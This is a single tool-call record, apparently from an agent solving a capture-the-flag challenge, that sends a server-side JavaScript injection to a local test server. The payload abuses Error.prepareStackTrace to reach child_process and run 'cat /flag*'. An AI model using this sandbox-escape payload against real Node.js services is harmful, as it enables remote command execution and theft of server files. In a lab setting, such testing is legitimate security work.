# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, success if response contains flag or differs from baseline TypeError","directly_call_identifier":"ssjs_error_preparestacktrace_test","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"content-type\": \"application/x-www-form-urlencoded\", \"https\": \"auto\", \"keyword\": \"flag\", \"method\": \"POST\", \"post-params\": \"solution=Error.prepareStackTrace=(e,s)=\u003es[0].getFunction().constructor('return process')().mainModule.require('child_process').execSync('cat /flag*').toString();try{throw new Error()}catch(e){e.stack}\", \"redirect-times\": 3, \"show-request\": \"yes\", \"timeout\": 10, \"url\": \"http://127.0.0.1:32824/page\"}","next_movements":[{"id":"ssjs_error_preparestacktrace_test","op":"doing"}]}
```

